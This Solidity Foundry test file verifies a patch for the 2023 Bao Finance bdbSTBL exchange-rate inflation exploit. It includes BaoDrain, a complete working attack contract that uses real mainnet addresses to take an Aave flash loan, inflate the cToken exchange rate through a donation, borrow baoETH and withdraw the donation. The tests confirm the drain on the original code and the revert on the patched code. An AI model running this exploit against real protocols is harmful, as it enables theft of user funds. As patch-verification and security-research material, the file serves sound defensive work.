// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Bao Finance bdbSTBL exchange-rate inflation (Jul 2023).
//
// The fix (patch/fix.diff): CToken.redeemFresh() rounds redeemTokens UP when
// redeemUnderlying(amount) does not divide evenly by the exchange rate, instead of
// truncating. The patched runtime in patch/runtime/<address>.hex is the patched
// CErc20Delegate source compiled with the on-chain contract's exact compiler settings
// (Solidity 0.5.16, optimizer 200 runs); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. Both bdbSTBL and bdbaoETH delegatecall into that implementation.
//
// Run offline: _shared/run_poc.sh 2023-07-Bao_exp --match-path test/Bao_patch.sol -vv


interface IERC20 {
    function balanceOf(address owner) external view returns (uint256);
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
}

interface IbSTBL is IERC20 {
    function joinPool(uint256 poolAmountOut) external;
    function exitPool(uint256 poolAmountIn) external;
}

interface IbdbSTBL is IERC20 {
    function mint(uint256 mintAmount, bool enterMarket) external returns (uint256);
    function redeem(uint256 redeemTokens) external returns (uint256);
    function redeemUnderlying(uint256 redeemAmount) external returns (uint256);
}

interface ICErc20Delegate {
    function borrow(uint256 borrowAmount) external returns (uint256);
}

interface IAaveFlashloan {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;

    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
}

interface IBalancerVault {
    enum SwapKind {
        GIVEN_IN,
        GIVEN_OUT
    }

    struct SingleSwap {
        bytes32 poolId;
        SwapKind kind;
        address assetIn;
        address assetOut;
        uint256 amount;
        bytes userData;
    }

    struct FundManagement {
        address sender;
        bool fromInternalBalance;
        address payable recipient;
        bool toInternalBalance;
    }

    function swap(
        SingleSwap memory singleSwap,
        FundManagement memory funds,
        uint256 limit,
        uint256 deadline
    ) external payable returns (uint256 amountCalculated);
}

interface Uni_Router_V3 {
    struct ExactOutputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountOut;
        uint256 amountInMaximum;
        uint160 sqrtPriceLimitX96;
    }

    function exactOutputSingle(
        ExactOutputSingleParams memory params
    ) external payable returns (uint256 amountIn);
}


/// The DeFiHackLabs attack from test/Bao_exp.sol (run inline there), as the standalone
/// exploit contract the EVM Playground deploys, so it can run against both versions.
contract BaoDrain {
    IERC20 USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IERC20 aUSDC = IERC20(0xBcca60bB61934080951369a648Fb03DF4F96263C);
    IERC20 aDAI = IERC20(0x028171bCA77440897B824Ca71D1c56caC55b68A3);
    IbSTBL bSTBL = IbSTBL(0x5ee08f40b637417bcC9d2C51B62F4820ec9cF5D8);
    IERC20 baoETH = IERC20(0xf4edfad26EE0D23B69CA93112eccE52704E0006f);
    IERC20 WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IbdbSTBL bdbSTBL = IbdbSTBL(0xb0f8Fe96b4880adBdEDE0dDF446bd1e7EF122C4e);
    ICErc20Delegate bdbaoETH = ICErc20Delegate(0xe853E5c1eDF8C51E81bAe81D742dd861dF596DE7);
    IBalancerVault Balancer = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    Uni_Router_V3 Router = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
    IAaveFlashloan AaveV2 = IAaveFlashloan(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);

    function run() external {
        USDC.approve(address(AaveV2), type(uint256).max);
        DAI.approve(address(AaveV2), type(uint256).max);
        aUSDC.approve(address(bSTBL), type(uint256).max);
        aDAI.approve(address(bSTBL), type(uint256).max);
        bSTBL.approve(address(bdbSTBL), type(uint256).max);
        baoETH.approve(address(Balancer), type(uint256).max);
        WETH.approve(address(Router), type(uint256).max);

        address[] memory assets = new address[](2);
        assets[0] = address(USDC);
        assets[1] = address(DAI);
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 17_550_000 * 1e6;
        amounts[1] = 17_510_000 * 1e18;
        uint256[] memory modes = new uint256[](2);
        modes[0] = 0;
        modes[1] = 0;
        AaveV2.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external payable returns (bool) {
        AaveV2.deposit(address(USDC), amounts[0], address(this), 0);
        AaveV2.deposit(address(DAI), amounts[1], address(this), 0);
        bSTBL.joinPool(34_819_000 * 1e18 + 1); // mint bSTBL underlying token with aUSDC and aDAI

        bdbSTBL.mint(1, true); // mint 5 bdbSTBL from 1 wei of bSTBL (genesis exchange rate = 0.2)
        bdbSTBL.redeem(3); // redeem 3 bdbSTBL, leaving totalSupply = 2 bdbSTBL

        bSTBL.transfer(address(bdbSTBL), 34_819_000 * 1e18); // donate underlying token to inflate bdbSTBL exchangeRate
        bdbaoETH.borrow(41.3 ether);
        bdbSTBL.redeemUnderlying(34_819_000 * 1e18); // redeem almost all the donated underlying back out

        bSTBL.exitPool(34_819_000 * 1e18); // burn underlying token to get aUSDC and aDAI back

        AaveV2.withdraw(address(USDC), amounts[0] - 1, address(this));
        AaveV2.withdraw(address(DAI), amounts[1] - 1, address(this));

        swapbaoETHToUSDCAndDAI();
        return true;
    }

    function swapbaoETHToUSDCAndDAI() internal {
        IBalancerVault.SingleSwap memory singleSwap = IBalancerVault.SingleSwap({
            poolId: 0x1a44e35d5451e0b78621a1b3e7a53dfaa306b1d000000000000000000000051b,
            kind: IBalancerVault.SwapKind.GIVEN_IN,
            assetIn: address(baoETH),
            assetOut: address(WETH),
            amount: baoETH.balanceOf(address(this)),
            userData: new bytes(0)
        });
        IBalancerVault.FundManagement memory funds = IBalancerVault.FundManagement({
            sender: address(this),
            fromInternalBalance: false,
            recipient: payable(address(this)),
            toInternalBalance: false
        });
        Balancer.swap(singleSwap, funds, 39 ether, block.timestamp);

        Uni_Router_V3.ExactOutputSingleParams memory param1 = Uni_Router_V3.ExactOutputSingleParams({
            tokenIn: address(WETH),
            tokenOut: address(USDC),
            fee: 500,
            recipient: address(this),
            deadline: block.timestamp,
            amountOut: 15_795 * 1e6 + 10,
            amountInMaximum: type(uint256).max,
            sqrtPriceLimitX96: 0
        });
        Router.exactOutputSingle(param1);
        Uni_Router_V3.ExactOutputSingleParams memory param2 = Uni_Router_V3.ExactOutputSingleParams({
            tokenIn: address(WETH),
            tokenOut: address(DAI),
            fee: 500,
            recipient: address(this),
            deadline: block.timestamp,
            amountOut: 15_759 * 1e18 + 10,
            amountInMaximum: type(uint256).max,
            sqrtPriceLimitX96: 0
        });
        Router.exactOutputSingle(param2);
    }
}

interface ICTokenView {
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function exchangeRateStored() external view returns (uint256);
    function exchangeRateCurrent() external returns (uint256);
    function getCash() external view returns (uint256);
    function borrowBalanceStored(address account) external view returns (uint256);
    function repayBorrow(uint256 repayAmount) external returns (uint256);
}

contract BaoPatchTest is Test {
    address constant CTOKEN_IMPL = 0xDb3401beF8f66E7f6CD95984026c26a4F47eEe84; // CErc20Delegate
    address constant BDBSTBL = 0xb0f8Fe96b4880adBdEDE0dDF446bd1e7EF122C4e; // collateral cToken
    address constant BDBAOETH = 0xe853E5c1eDF8C51E81bAe81D742dd861dF596DE7; // borrowed cToken
    address constant BSTBL = 0x5ee08f40b637417bcC9d2C51B62F4820ec9cF5D8;
    address constant BAOETH = 0xf4edfad26EE0D23B69CA93112eccE52704E0006f;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    string constant PATCHED_RUNTIME = "patch/runtime/0xdb3401bef8f66e7f6cd95984026c26a4f47eee84.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_620_870);
        vm.label(CTOKEN_IMPL, "CErc20Delegate");
        vm.label(BDBSTBL, "bdbSTBL");
        vm.label(BDBAOETH, "bdbaoETH");
        vm.label(BSTBL, "bSTBL");
        vm.label(BAOETH, "baoETH");
    }

    function _applyPatch() internal {
        vm.etch(CTOKEN_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack borrows 41.3 baoETH against a donation it
    /// then withdraws, and nets ~23.52 WETH.
    function test_vulnerable_exploitDrainsBaoEthMarket() public {
        uint256 cashBefore = IERC20(BAOETH).balanceOf(BDBAOETH);
        BaoDrain exploit = new BaoDrain();
        exploit.run();
        uint256 profit = IERC20(WETH).balanceOf(address(exploit));
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: bdbaoETH baoETH cash lost", cashBefore - IERC20(BAOETH).balanceOf(BDBAOETH), 18);
        assertGt(profit, 23 ether, "vulnerable market should be drained");
        assertEq(cashBefore - IERC20(BAOETH).balanceOf(BDBAOETH), 41.3 ether, "41.3 baoETH borrowed");
        assertEq(ICTokenView(BDBAOETH).borrowBalanceStored(address(exploit)), 41.3 ether, "debt left unpaid");
    }

    /// Patched: redeemUnderlying of the donation now costs both cTokens, the Comptroller
    /// rejects it, the attacker cannot get its bSTBL back, and the transaction reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 cashBefore = IERC20(BAOETH).balanceOf(BDBAOETH);
        uint256 supplyBefore = ICTokenView(BDBSTBL).totalSupply();
        BaoDrain exploit = new BaoDrain();
        vm.expectRevert("SafeMath: subtraction overflow");
        exploit.run();
        emit log_named_decimal_uint("patched: attacker WETH", IERC20(WETH).balanceOf(address(exploit)), 18);
        emit log_named_decimal_uint("patched: bdbaoETH baoETH cash", IERC20(BAOETH).balanceOf(BDBAOETH), 18);
        assertEq(IERC20(WETH).balanceOf(address(exploit)), 0, "attacker must not profit");
        assertEq(IERC20(BAOETH).balanceOf(BDBAOETH), cashBefore, "bdbaoETH keeps its baoETH");
        assertEq(ICTokenView(BDBAOETH).borrowBalanceStored(address(exploit)), 0, "no debt left behind");
        assertEq(ICTokenView(BDBSTBL).totalSupply(), supplyBefore, "bdbSTBL supply unchanged");
    }

    /// The key step on its own: after mint(1) / redeem(3) / donate / borrow, the same
    /// redeemUnderlying(donation) is rejected (Comptroller error code, nothing burned or paid).
    function test_patched_redeemUnderlyingOfDonationRejected() public {
        _applyPatch();
        // fund this test with the same 34,819,000e18 + 1 bSTBL the attack mints via joinPool
        deal(BSTBL, address(this), 34_819_000 * 1e18 + 1);
        IERC20(BSTBL).approve(BDBSTBL, type(uint256).max);
        IbdbSTBL(BDBSTBL).mint(1, true);
        IbdbSTBL(BDBSTBL).redeem(3);
        IERC20(BSTBL).transfer(BDBSTBL, 34_819_000 * 1e18);
        assertEq(ICTokenView(BDBAOETH).borrowBalanceStored(address(this)), 0);
        assertEq(ICErc20Delegate(BDBAOETH).borrow(41.3 ether), 0, "borrow against the real donation is allowed");
        uint256 err = IbdbSTBL(BDBSTBL).redeemUnderlying(34_819_000 * 1e18);
        emit log_named_uint("patched: redeemUnderlying error code", err);
        assertGt(err, 0, "redeem must be rejected");
        assertEq(ICTokenView(BDBSTBL).balanceOf(address(this)), 2, "both cTokens kept");
        assertEq(IERC20(BSTBL).balanceOf(address(this)), 0, "attacker gets no bSTBL back");
        assertGe(IERC20(BSTBL).balanceOf(BDBSTBL), 34_819_000 * 1e18, "donation stays in the market as collateral");
    }

    /// The patch keeps supply/redeem working for an honest user: redeemUnderlying pays the
    /// exact amount and burns ceil(amount / exchangeRate) cTokens; redeem(tokens) is unchanged.
    function test_patched_mintAndRedeemStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(BSTBL, alice, 1_000 ether);
        vm.startPrank(alice);
        IERC20(BSTBL).approve(BDBSTBL, type(uint256).max);
        assertEq(IbdbSTBL(BDBSTBL).mint(1_000 ether, true), 0, "mint ok");
        uint256 cTokens = ICTokenView(BDBSTBL).balanceOf(alice);
        emit log_named_uint("alice cTokens", cTokens);
        vm.stopPrank();

        // make the exchange rate a non-round number (a small donation from someone else)
        deal(BSTBL, address(this), 12_345);
        IERC20(BSTBL).transfer(BDBSTBL, 12_345);
        uint256 rate = ICTokenView(BDBSTBL).exchangeRateCurrent();
        emit log_named_uint("exchange rate", rate);

        vm.startPrank(alice);
        uint256 amount = 1 ether;
        uint256 floorTokens = (amount * 1e18) / rate;
        uint256 ceilTokens = (amount * 1e18 + rate - 1) / rate;
        assertEq(ceilTokens, floorTokens + 1, "amount does not divide evenly");
        uint256 before = ICTokenView(BDBSTBL).balanceOf(alice);
        assertEq(IbdbSTBL(BDBSTBL).redeemUnderlying(amount), 0, "redeemUnderlying ok");
        assertEq(IERC20(BSTBL).balanceOf(alice), amount, "exact amount paid");
        assertEq(before - ICTokenView(BDBSTBL).balanceOf(alice), ceilTokens, "rounded up");

        uint256 rest = ICTokenView(BDBSTBL).balanceOf(alice);
        assertEq(IbdbSTBL(BDBSTBL).redeem(rest), 0, "redeem all ok");
        assertEq(ICTokenView(BDBSTBL).balanceOf(alice), 0);
        emit log_named_decimal_uint("alice bSTBL after full exit", IERC20(BSTBL).balanceOf(alice), 18);
        assertGe(IERC20(BSTBL).balanceOf(alice), 999.99 ether, "alice gets her deposit back");
        vm.stopPrank();
    }
}
